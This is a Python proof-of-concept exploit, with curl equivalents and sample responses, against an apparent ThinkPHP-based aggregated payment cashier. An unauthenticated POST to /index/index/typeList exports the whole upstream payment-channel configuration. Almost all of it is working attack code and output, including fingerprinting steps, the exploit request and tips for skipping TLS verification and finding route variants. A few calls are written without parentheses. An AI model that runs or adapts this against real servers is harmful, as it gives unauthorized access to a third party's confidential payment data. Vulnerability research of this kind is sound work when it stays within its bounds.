#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
第四方聚合收银台（ThinkPHP）POST /index/index/typeList 未授权导出全量上游支付通道配置
用法：
 python3 poc_cashier_typelist_unauth.py https://<host>:<port>
只读，不调用任何下单接口。
"""
import sys, json, ssl, urllib.request, collections, time

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://<host>:<port>").rstrip("/")
CTX = ssl.create_default_context
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE # 纯 IP 证书，必须跳过校验

def req(path, data=None, headers=None):
 h = {
 "User-Agent": "Mozilla/5.0",
 "X-Requested-With": "XMLHttpRequest",
 "Referer": BASE + "/",
 }
 if data is not None:
 h["Content-Type"] = "application/x-www-form-urlencoded; charset=UTF-8"
 if headers:
 h.update(headers)
 r = urllib.request.Request(BASE + path, data=data, headers=h, method="POST" if data is not None else "GET")
 with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
 return resp.status, resp.headers, resp.read

def main:
 # 1) 指纹
 try:
 st, hd, body = req("/")
 print("[*] GET / -> %s, %d B, server=%s" % (st, len(body), hd.get("Server")))
 except Exception as e:
 print("[-] 首页不可达：%s" % e)
 return

 # 2) 负控：空 body 应返回参数错误（证明不是鉴权拦截）
 try:
 st, hd, body = req("/index/index/typeList", data=b"")
 print("[*] 空 body -> %s %s" % (st, body[:200].decode("utf-8", "ignore")))
 except Exception as e:
 print("[-] 负控失败：%s" % e)

 time.sleep(2)

 # 3) 未授权导出
 st, hd, body = req("/index/index/typeList", data=b"is_mobile=pc&userid=0")
 print("[*] POST typeList -> %s, %d B" % (st, len(body)))
 try:
 js = json.loads(body.decode("utf-8", "ignore"))
 except Exception:
 print("[-] 非 JSON，前 500B：%s" % body[:500])
 return

 if js.get("code") != 200:
 print("[-] 未命中，响应：%s" % js)
 return

 data = js.get("data") or []
 rows, up = [], collections.Counter
 for cat in data:
 for p in cat.get("payment") or []:
 rows.append(p)
 up[p.get("payment_id")] += 1
 print("[+] 命中：类别=%d 通道=%d 上游payment_id分布=%s" % (len(data), len(rows), dict(up)))
 for cat in data:
 print(" - %s: %d 条" % (cat.get("name"), len(cat.get("payment") or [])))
 for p in (cat.get("payment") or [])[:6]:
 print(" id=%s payment_id=%s code=%s min=%s max=%s fee=%s name=%s"
 % (p.get("id"), p.get("payment_id"), p.get("code"),
 p.get("min"), p.get("max"), p.get("fee_rate"), p.get("name")))
 with open("typelist.json", "w", encoding="utf-8") as f:
 json.dump(js, f, ensure_ascii=False, indent=2)
 print("[*] 原始响应已存 typelist.json")

if __name__ == "__main__":
 main

# ================= 原始请求包（curl 等价） =================
# - 1) 指纹 -
# curl -k -D - "https://TARGET:PORT/"
# → HTTP/2 200
# server: nginx/1.14.1
# set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX
# [... 18410B 收银台首页，copyright「XX快速充值中心」 ...]
#
# - 2) 负控：空 body -
# curl -k -X POST "https://TARGET:PORT/index/index/typeList" -H 'Content-Type: application/x-www-form-urlencoded'
# → 200 {"code":400,"message":"参数错误!"}
#
# - 3) 未授权导出全量通道 -
# curl -k -X POST 'https://TARGET:PORT/index/index/typeList' \
# -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
# -H 'X-Requested-With: XMLHttpRequest' \
# -H 'Referer: https://TARGET:PORT/' \
# -d 'is_mobile=pc&userid=0'
# → 200 (10692B)
# {"code":200,"message":"成功!","data":[
# {"id":2,"name":"支付宝","payment":[
# {"id":303,"category_id":1,"payment_id":251,"name":"支付宝-通道A","code":"138","status":"normal","min":100,"max":500,"fee_rate":"0.000","is_name":0,...},
# {"id":308,"payment_id":251,"code":"135","min":200,"max":2000,"fee_rate":"0.060"},
# {"id":533,"payment_id":274,"code":"8311","min":50,"max":100},
# {"id":526,"payment_id":273,"code":"608","min":50,"max":500,"fee_rate":"0.133"},
# {"id":505,"payment_id":272,"code":"914"},
# {"id":543,"payment_id":272,"code":"300","max_limit":"1111.00"},
# {"id":534,"payment_id":273,"code":"607"},
# {"id":528,"payment_id":274,"code":"8312"}
# ]},
# {"id":3,"name":"微信","payment":[...]},
# {"id":4,"name":"云闪付","payment":[]},
# {"id":5,"name":"QQ支付","payment":[...]}
# ]}
#
# - 4) 统计口径 -
# categories=4, channels=23
# 上游 payment_id 分布 {251:4, 272:7, 273:6, 274:4}（跨支付宝/微信/QQ支付三类共用同一上游）
#
# ================= 判据 / 坑 =================
# 成立判据：code=200 且 data[*].payment 非空、每条含 payment_id + code(+fee_rate)。
# 反证情形（结论不成立）：不带 userid/is_mobile 或换出口 IP 时返回登录/鉴权错误而非 code:200 列表。
# 坑1：TLS 为纯 IP 证书 → curl 必须 -k，python 要 close 证书校验。
# 坑2：本机系统代理会劫持 → curl 加 --noproxy '*'。
# 坑3：路由前缀可能变体（/index/index/getTypeList、/api/typeList）→ 从首页 JS grep "typeList"。
# 坑4：参数名大小写与取值需一致：is_mobile=pc、userid=0（缺一即 400）。
# 红线：不要调 /index/index/gopay* 之类下单接口，保持只读。